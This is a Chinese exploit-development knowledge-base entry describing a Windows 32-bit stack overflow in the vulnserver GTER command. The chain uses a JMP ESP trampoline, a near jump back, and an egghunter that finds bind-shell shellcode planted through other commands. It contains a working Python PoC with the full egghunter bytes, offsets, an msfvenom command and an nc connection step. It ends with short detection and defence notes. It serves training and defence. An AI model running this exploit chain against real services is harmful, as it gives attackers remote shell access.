---
id: binary-pwn-stack-win32-short-buffer-egghunter-second-stage-other-commands
title: Windows 32 位栈溢出栈空间过短：短跳回跳板 + egghunter 扫描其他命令缓冲区里的二阶段 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-short-stack-buffer-egghunter-second-stage
aliases:
- egghunter
- vulnserver GTER
- CaptCapt 标签
- 二阶段 shellcode 其他命令
- JMP ESP 后短跳
- 栈空间不足 egghunter
tags:
- pwn
- stack
- windows
- win32
- egghunter
- vulnserver
- jmp-esp
- shellcode
- two-stage
- exploit-dev
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V745
  verified_at: '2026-11-14T09:37:03+08:00'
  notes: 已对照原文与全部 18 张图核对：EIP 偏移 147、ESP 后 20 字节、总可控 171 字节（图 03）、JMP ESP 0x625011AF/essfunc.dll（图 08）、egghunter 32 字节（图 13-14）、msfvenom shell_bind_tcp 355 字节（图 15）、STATS CaptCapt 命中（图 16）、4444 LISTENING 与 XP shell（图 17-18）均一致。主要修正：短跳操作码按图 09/12 实际生效值改为 \xe9\x64\xff\xff\xff（rel32=-156，回退 151 字节到 A 区起点 0x00B7F975）；mona assemble 输出的 \xe9\x69 未计 5 字节指令长度，卡内原 PoC 误用。PoC 未在本机复跑。
---

## 一句话结论

当 Windows 32 位服务栈溢出只能覆盖很少的 EIP 后空间、放不下完整 shellcode 时，先用模块内 `JMP ESP` 落到 EIP 后的短缓冲区，再近跳回栈上较大的一段缓冲区放 32 字节 egghunter；egghunter 用标记（如 `Capt`）逐页扫描进程内存，命中通过同服务其他命令预先发送进内存的二阶段 shellcode（标记 `CaptCapt`）后跳转执行，最终获得监听端口的 shell。

## 原理

- **可利用空间测算**：示例 vulnserver 的 GTER 命令在偏移 147 覆盖 EIP（`!mona findmsp` 显示 EIP 偏移 147、ESP 偏移 151、cyclic 长度 171），EIP 后只剩 20 字节；前段 147 字节也不足以容纳 355 字节的 bind shellcode，可写总空间约 171 字节。
- **跳板与短跳回**：在非 ASLR 的 `essfunc.dll` 中找到 `JMP ESP`（示例 0x625011AF），EIP 填该地址后跳到 ESP 处的 20 字节 C 区；A 区起点 0x00B7F975 与 C 区起点 0x00B7FA0C 相差 151 字节（0x97），在 C 区开头放 5 字节近跳 `\xe9\x64\xff\xff\xff`（rel32=-156，从指令末尾回退 151 字节正好落在 A 区起点）。注意 `!mona assemble -s "JMP 0xFFFFFF69"` 直接输出的是 `\xe9\x69\xff\xff\xff`（rel32=-151，未计入 5 字节指令长度，直接用会落到 A 区 +5），原文最终代码改用 `\xe9\x64...`，调试器确认跳到 0x00B7F975。
- **egghunter 的定位**：A 区 147 字节足以容纳 32 字节 egghunter；用 `mona egg -t Capt -cpb "\x00"` 生成不含 NULL 的 egghunter。它在 Ring3 逐页探测可访问内存（`INT 2E` 调用 `NtAccessCheckAndAuditAlarm`，异常则跳到下一页），每 4 字节比较标签 `0x74706143`（小端 "Capt"），要求连续两处命中以避免误报，命中后 `jmp edi` 指向标签后的 shellcode。
- **为什么二阶段能放进内存**：目标服务还实现了 STATS、RTIME、LTIME、SRUN、TRUN、GMON、GDOG、HTER、LTER、KSTAN 等命令，它们把攻击者发送的数据复制/保存到进程内存（堆缓冲区等）且处理完不退出进程；向这些命令发送 `command + "CaptCapt" + shellcode`，shellcode 就会常驻进程内存，供 egghunter 扫描命中。
- **执行链**：溢出触发 → EIP=JMP ESP → ESP 处短跳回 A 区 → 执行 egghunter → 扫描到 STATS 等命令缓冲区中的 "CaptCapt" 标签 → 跳转执行其后的 msfvenom `windows/shell_bind_tcp`（355 字节，`EXITFUNC=thread`、`-b "\x00"`）→ 目标 0.0.0.0:4444 进入 LISTENING，连接即得 shell。
- 为什么成立：egghunter 把「必须在一段连续可控缓冲区里放完整 shellcode」拆成「小空间放搜索器 + 大空间任意位置放载荷」，牺牲一次内存扫描换取对碎片化/过短缓冲区的利用能力；前提是目标进程内存中确实存在一块存有标记+shellcode 的可执行区域。

## 触发条件

- Windows 32 位服务存在栈溢出，EIP 可精确覆盖，但 EIP 后的连续可控空间不足以放下完整 shellcode。
- 模块未启用 ASLR（或地址可预测），存在可用的 `JMP ESP`/其它跳板 gadget，且 gadget 地址/短跳操作码不含坏字符。
- 溢出路径的坏字符集可控（示例仅 `\x00` 为坏字符，需要分段发送完整字节表确认）。
- 目标进程内存在其它可由攻击者写入并保持的数据缓冲区（其它命令、日志、解析缓存等），且内存可执行（DEP 关闭）。
- 栈/堆可执行；若目标启用 DEP，需要改用 ROP/VirtualProtect 等绕过后再执行 egghunter 或二阶段。

## 利用步骤

1. 用 SPIKE/自写脚本 fuzz 确认崩溃点（示例 GTER 命令约 5000 字节崩溃），在调试器中确认 EIP/ESP 覆盖情况。
2. `!mona pc 5000` 生成 cyclic 定位 EIP 偏移（示例 147），并确认 EIP 后仅 20 字节可控。
3. 分段发送 `\x01-\x9f` 与 `\xa0-\xff` 字节表定位坏字符（示例仅 `\x00`）。
4. `!mona jmp -r esp -m "essfunc.dll"` 找 `JMP ESP`（示例 0x625011AF）；用 `!mona assemble -s "JMP 0xFFFFFF69"` 辅助计算回跳操作码时注意其 rel32 未计指令长度，实际需用 `\xe9\x64\xff\xff\xff`（rel32=-156）回退 151 字节到 A 区起点。
5. `!mona egg -t Capt -cpb "\x00"` 生成 32 字节 egghunter，放入 A 区开头，其余用无害字节填充至偏移 147。
6. 构造第一段 payload：`egghunter + 填充 + JMP_ESP + 近跳 + C 填充`，通过 GTER 发送。
7. 先用其它命令（STATS/RTIME/.../KSTAN）发送 `command + "CaptCapt" + shellcode`，把二阶段放入内存；再发送 GTER 第一段触发 egghunter。
8. 目标监听 4444 端口后用 nc 连接，执行命令验证权限。

## PoC

```python
# 关键逻辑（完整脚本见原文；地址/偏移按目标调整）
egghunter = ("\x66\x81\xca\xff\x0f\x42\x52\x6a\x02\x58\xcd\x2e\x3c\x05\x5a\x74"
             "\xef\xb8\x43\x61\x70\x74\x8b\xfa\xaf\x75\xea\xaf\x75\xe7\xff\xe7")

buffer  = egghunter
buffer += "A" * (147 - len(buffer))
buffer += "\xAF\x11\x50\x62"      # JMP ESP @ essfunc.dll 0x625011AF
buffer += "\xe9\x64\xff\xff\xff"  # JMP rel32=-156：从指令末尾回退 151 字节到 A 区起点
buffer += "C" * (5000 - len(buffer))

# 二阶段：先用其它命令把 shellcode 放进内存
for command in ["STATS ", "RTIME ", "LTIME ", "SRUN ", "TRUN ",
                "GMON ", "GDOG ", "HTER ", "LTER ", "KSTAN "]:
    s = socket.socket(); s.connect((host, port)); s.recv(1024)
    s.send(command + "CaptCapt" + shellcode)
    s.recv(1024); s.close()

# 再用 GTER 触发 egghunter
s = socket.socket(); s.connect((host, port)); s.recv(1024)
s.send("GTER /.:/" + buffer)
```

```bash
# 二阶段 shellcode 生成
msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -b "\x00" -f c
# 执行后目标监听 4444
nc -v <target> 4444
```

说明：PoC 按原文流程整理，未在本机复跑；示例环境为 Windows XP + vulnserver，偏移与 gadget 需按目标二进制重新计算。

## 变体与关联

- 变体：标记可自定义（`mona egg -t`），egghunter 也可用于 HTTP 头、环境变量等小空间；二阶段可改用 `windows/shell_reverse_tcp`、`meterpreter` 或自定义 stager。
- 变体：DEP 开启时 egghunter 需要先 ROP 调 `VirtualProtect`/`VirtualAlloc` 把目标页改为可执行，或改用全 ROP 链。
- 关联：[[binary-pwn-stack-win32-ascii-charset-jmp-esp-alpha-mixed]]（同一 vulnserver/essfunc.dll 的字符集受限栈溢出）、[[binary-pwn-stack-win-dep-ret2libc-virtualprotect-bypass]]（DEP 绕过）、[[binary-pwn-stack-win32-aslr-partial-overwrite-jmp-eax]]（同类 Win32 栈溢出的地址泄露/部分覆盖思路）。
- 边界：ASLR 使 JMP ESP 不可预测、坏字符包含跳板/短跳字节、目标不保留其它命令的缓冲区、或内存不可执行且无 DEP 绕过时链不成立。

## 检测与防御

- 检测：进程中出现逐页探测内存的 egghunter 指令序列（`0x66 0x81 0xCA 0xFF 0x0F`，INT 2E 0xCD 0x2E）；短时间内大量触发单字节异常被吞掉；服务进程内存中四字节重复标签（如 CaptCapt）；异常监听端口（示例 4444）；同一服务收到多组非常规命令载荷。
- 防御：启用 DEP/ASLR/GS/CFG 等缓解；对所有命令输入做长度校验与边界检查；避免把整段用户数据长期保存在可执行内存；EDR 监控 egghunter 特征与异常内存扫描行为。
